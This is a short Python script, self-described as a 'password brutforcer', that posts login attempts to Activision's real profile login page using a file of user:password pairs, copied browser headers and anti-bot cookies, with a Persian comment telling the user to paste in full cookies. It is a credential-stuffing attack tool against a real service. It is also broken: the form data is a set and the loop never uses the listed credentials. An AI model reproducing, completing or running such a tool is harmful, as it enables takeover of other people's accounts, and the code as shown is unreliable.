import requests
import argparse
def main(passlist):
    headers = {
        "Host": "xo-client.activision.com",
        "User-Agent": "Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.9",
        "Accept-Encoding": "gzip, deflate, br, zstd",
        "Content-Type": "application/x-www-form-urlencoded",
        "Origin": "https://profile.activision.com",
        "Sec-GPC": "1",
        "Connection": "keep-alive",
        "Referer": "https://profile.activision.com/",
        "Cookie": "ak_bmsc=F5C7926703BB847EE05098FB276E3D17~000000000000000000000000000000~YAAQjVgDF9nWgdOhAQAAcHKP2QHGWLemko5nzNGVZ/Jwv9GqPQUawt121JcxTL1VNSiC5xh1FwbmsSY7eJqjSl/0WE7+eNSPYarx1c+mzxbXhx6X6Q2dVCXYuRiXN50j4ezjw3hZ/505jVm8udQ7alZ1ux7oUBD0ngG+9juKZHXBreNxPwjkO3g20SrYiNjuw5EWel3s3OvAkyQcsIi0Uz6xDwYvMol2KrK4CzifaaLN6IOjD6miiw9T6DX2Iz+8QxgBInlohske+EDxbnK2XVeqputDXYoKJiJBwc80L+o4ebUPpm+jGR151QEs97NNqJtd3xLB1gWoxyALBysUeqZCbQ7RFPS+z6cfIW9iAYkkB7i4wFmfD/S7fjdOGFwvXYSyNGpJCtKgskKAZzOe7BJnokKomBOoDBJ9wUc45yFq5AeJWYtio8KDFS0fca8YfnEWuU6nUk3/mHJcSeTxH9YPj+kr7KchWxFL5N3DRO+xkia3Iga4/5Gx; bm_sv=0BAE89336A9B7E6FAEBDB5E999CE9F99~YAAQR08VAsAMz8+hAQAARt+X2QFCgvTjwydCKn+5rUVHPs1LEzHECgO+OorE5YXwr4lZ80dlrXa2Qr3PmKImTjzMhqRh+TbO+cWV0E8FXCAHX41i6ysvXsKKYFHqMFXvzsgn5GRTi5m78hH3HjIK4RW09PWHK5kt1fJak+c5iaDqpIZv9XdO2OOPGf3WHF7sS1S4smkCCO1BQYhov/BQmTUpj1T/BDX+6OcfLBWrurSed70TXE2BVsAXF3dvT+xgc7TDag==~1; ATVI_SOURCE_DOMAIN=activision.com; xl_returnUrl=aHR0cHM6Ly93d3cuYWN0aXZpc2lvbi5jb20vZ2FtZXMvY2FsbC1vZi1kdXR5L2NhbGwtb2YtZHV0eS1tb2JpbGU=; xl_referer=https://www.activision.com/; ATVI_LOCALE=en; _abck=A285027638D591B3CA139037ED6B9650~0~YAAQR08VAuEMz8+hAQAA8eSX2RAienYnZm5J8rCWiHyxp4YQudp8jHNQ1YiGV5Iv+9+goOQ4qtPm/ljemlB15Qj9e7dygFf6Cqjypr3RJydOJjgnSCcdHSmagUpCIgHf38TetdrvVMH31VdnqfbyWjUggsFfk4va5UIbX9DUxX280UpNfPsP2diKTPsF96TdeM1U2hJvTJB8mT1/QpDsa2jlWbAyHThx0sK9AvTqsH8OvpW8HwJaLtna3HcjKXAVfAyGH9lCboCii3a9OFaf70Jy9nskDUmGsCEOO49nROvQnwofAvD/d91pm222E2Qe5TL2m3IwkUmYqb/VHdj3H4RJaXBTv3tqFrVVAQHZD5yCFWJiSoYW8skWO8Ibt7ZapOQIozGdkiW0mWgvXrKIYEd9D+vDPBknkHoYGT0u+x9gRzsXgWZq2Nz3lU4LEboLhgQli7FB8KbJJfDc5k0VCspKbkFdfEMcPy/3C4kxe23zYsLQaarWjrTW7F0E2nmMM9rbfgZB/ywZW2/6yaYJf0dg40a5oMhRfFK3toajMz/Tuzq6byteL1sT+Km8vupKsXRI9YL4FTcir8SvfDNYn2E2ns546ZJhMCtx4W4P5YzwnnSZ4M6sNrNbl6ZMSM9c5AOXqCxMpkVg2Papcc7sopMZID9ngNFha/+hqwMg35y4Sa+i7lQjN6YAYFhW+piwODqSzJseyYH2D35a0dtfvfdKsYoGvCOeKpwoH0HbTyfhun8cwFWgEAjwh/Bfppw2MTRIqfYKtOz5urEiQrz1+QiUMnjKacNY7+/AOEXjGmHi8TJJFQnLbvS9VI3DL+jVVMwgFkouCqcvXhFkYX0xQ8EEh7IbNVpvpSxIpG5uHAJTiafBpz3TDOmHOkG5KdelnpsX6e33QhCwIzXsXcpe29/nacrdpx3XmLAku3kE45GGchCv7fRUNmCep/UPucoDGnNV+je7rp5qwvv68zDsS2+f8TBNS7+MV+JD9qMRzFFSjhalisOkuZPim7WJ80zjQ9kiWLbPkZSCG6yjGDjKSVrSsp2K4jlJfV0Ne8SEmEe0V2Y/F+PPluuYbvetxT1I5g==~-1~-1~1794655014~AAQAAAAG%2f%2f%2f%2f%2f9QTcOE428b3xT1vdbqHvPv2pnTCTgyIcWbRBqWoKaf1L7VAWITxEowUyRYWRCqOhfKBtq3y+IgHOGpZ6+5Gz%2fhh8BKaTEt+g18Tel2XYXFw%2f%2fgPn2dixhAJ2CJB8nRRvtAsQDo%3d~-1; bm_sz=61C620F5D8DFB11ADC394B37FBCEE128~YAAQR08VAsEMz8+hAQAARt+X2QF2VvF44tDNiY/yIqb885R/MJYspmuOJ8wWfgF9ovl8G8/l7od1aBuAGJb7OD0NzeczXt1Z4Wmn2wPqUuxkBYsSfdcRgTQFohPdc39n4hBvYK69kcq6v4UVCYn9Zg4uzc9b9uvJXrVjnQO9QH9XIF9U9MEyELSSVr1trBaKs4l6bg9igw6PXTcxLM882FBhXjsX9qxqB25QoRTxXa9pFOKg+20ediJrYIVQKKbEFoHfsrlTMNAQykKbkNQSk8zVtBIv5kFVwcHJHCJFKHK+zvqaJtGx4wVhodSh4lDRKzxj0SKwKPxE/OHJa9bX/m4rLPBMUmhDE5YzmdSY12w3yonirORt+ymJYy1bLOSPlRkpLh+uCnwjN2JUQY4+YvDGwoRCygl/oarMrZ0X5SGvrBUTWzCskXGlLtRQg339aR3bdc48wDR7+Q==~3551812~3753266; bm_mi=168DAE9A3805C3677F41F734C8579314~YAAQjVgDF4TWgdOhAQAAqGWP2QFzhTVtBROj4eGmZG2s2Ym6mZvhtcDP21aS2bb/eMBogY+6OuvZfxY2nOI/vlGc3hXHDVwLvbFMy/t59O0sWnk/M+PI6p3D8Y4+KVZITyxBhvnE3hnok7Y/gWEB1SO79SY2+K4ty8e9cUVcOs31o5OCGB8rH6Tym3ez2VOfOnlci5XFaszummrWCteDN9JhdRpoRQ/kAUDM+aHIlNuYwNg5Xk5BBLYGzy30pci4oFKbaHD/OMalkYoxb3BM7JlzM1XPXQWBMl5YL70l5Sq6btJvsHpOnIOOs3KENk1fb0AiT9VBGA==~1; OptanonConsent=isGpcEnabled=1&datestamp=Sat+Nov+14+2026+13%3A47%3A44+GMT%2B0330+(Iran+Standard+Time)&version=202512.1.0&browserGpcFlag=1&isIABGlobal=false&identifierType=Cookie+Unique+Id&consentId=78749e1d-f9c8-42f4-80f2-8df3de19d988&interactionCount=2&isAnonUser=1&iType=2&intType=2&hosts=&landingPath=NotLandingPage&groups=1%3A1%2C2%3A0%2C3%3A0%2C4%3A0%2C5%3A0; OptanonAlertBoxClosed=2026-11-14T10:17:44.018Z",  # ← کوکیها رو کامل کپی کن
        "Upgrade-Insecure-Requests": "1",
        "Sec-Fetch-Dest": "document",
        "Sec-Fetch-Mode": "navigate",
        "Sec-Fetch-Site": "same-site",
        "Sec-Fetch-User": "?1",
        "Priority": "u=0, i",
        "TE": "trailers",
    }
    post={
"loginToken=5c2497dd-b83e-61ba-d0be-a92c775ad1d8",
"loginUrl=https://profile.activision.com/login?locale=en&theme=activision.com",
"loginMfaUrl=https://profile.activision.com/login/2fa?locale=en&theme=activision.com",
"mfaPromptUrl=https://profile.activision.com/2fa/prompt?locale=en&theme=activision.com",
"recaptchaKey=6Lc1gpMrAAAAAI8h_nBljYMZKnSb1blNkKCXlqp5",
"recaptchaToken=",
"recaptchaAction=login",
"emailOrPhone=rrt@fdsfd.ggg",
"password=32323323"}
    url = "https://profile.activision.com/login"
    with open(passlist,"r") as f:
        for line in f:
            user,password = line.strip().split(":",1)
            false = b"false"
            req = requests.post(url,data=post,headers=headers)
            if req.status_code != 302 :
                print(req.text,user,password)

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="password brutforcer")
    parser.add_argument("passlist")
    args = parser.parse_args()
    passlist = args.passlist
    main(passlist)

